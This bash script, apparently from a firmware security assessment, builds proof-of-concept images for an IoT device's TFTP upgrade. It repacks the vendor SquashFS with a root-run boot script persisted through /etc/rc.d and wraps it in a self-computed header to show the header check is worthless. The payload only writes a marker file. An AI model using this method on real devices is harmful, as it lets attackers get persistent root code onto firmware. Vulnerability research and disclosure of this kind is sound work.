#!/bin/bash
# build_poc_images.sh <vendor .ubin> <out_dir>
# Builds the three files an attacker would place on their TFTP server for the SNMP-triggered upgrade.
# Needs unsquashfs/mksquashfs (on the analysis host: the iotverify conda env in PATH); scratch goes to
# $TMPDIR (set it to the report's _work/ when running there).
#
#   evil.bin     attacker image: the vendor rootfs with ONE added boot script (/pwned.sh, linked as
#                /etc/rc.d/S99zz-pwned); the bytes behind the SquashFS (data area, kernel uImage) are taken
#                unchanged from the vendor image; wrapped in the self-computed 512-byte header
#   vendor.bin   the unmodified vendor .ubin with the same kind of header (shows what the header is worth)
#   corrupt.bin  evil payload with one byte flipped while the header MD5 is left as it was
set -euo pipefail
UB="$1"; OUT="$2"; HERE="$(cd "$(dirname "$0")" && pwd)"
TMP="$(mktemp -d "${TMPDIR:-/tmp}/b1422.XXXXXX")"
trap 'rm -rf "$TMP"' EXIT
mkdir -p "$OUT" "$TMP/fs"
(umask 022; unsquashfs -no-progress -d "$TMP/fs" "$UB" > "$TMP/unsquashfs.log" 2>&1)
printf '#!/bin/sh\n# added by the B14-22 proof of concept: runs as root at the end of every boot\necho "pwned by B14-22 PoC" > /tmp/pwned\n' > "$TMP/fs/pwned.sh"
chmod 755 "$TMP/fs/pwned.sh"
ln -s /pwned.sh "$TMP/fs/etc/rc.d/S99zz-pwned"
# same filesystem parameters as the vendor image (unsquashfs -s): xz, 256 KiB blocks, no fragments
mksquashfs "$TMP/fs" "$TMP/root.sqfs" -comp xz -b 262144 -no-fragments -all-root -noappend -no-progress -no-xattrs \
	> "$TMP/mksquashfs.log" 2>&1
python3 - "$UB" "$TMP/root.sqfs" "$TMP/evil.ubin" <<'EOF'
import struct, sys
ub = open(sys.argv[1], 'rb').read()
sq = open(sys.argv[2], 'rb').read()
sq_end = struct.unpack('<Q', ub[0x40:0x48])[0]          # SquashFS superblock: bytes_used
kernel = ub.find(bytes.fromhex('27051956'), sq_end)     # uImage magic behind the root filesystem
open(sys.argv[3], 'wb').write(sq + ub[sq_end:])
print('vendor .ubin %d bytes: squashfs %d bytes, data area, kernel uImage at 0x%x (%d bytes)'
      % (len(ub), sq_end, kernel, len(ub) - kernel))
print('attacker payload: rebuilt squashfs %d bytes (vendor %d, %+d) + vendor bytes behind it = %d bytes'
      % (len(sq), sq_end, len(sq) - sq_end, len(sq) + len(ub) - sq_end))
EOF
python3 "$HERE/make_poc_image.py" wrap "$TMP/evil.ubin" "$OUT/evil.bin"
python3 "$HERE/make_poc_image.py" wrap "$UB" "$OUT/vendor.bin"
python3 "$HERE/make_poc_image.py" corrupt "$TMP/evil.ubin" "$OUT/corrupt.bin"
cd "$OUT" && sha256sum evil.bin vendor.bin corrupt.bin && ls -la
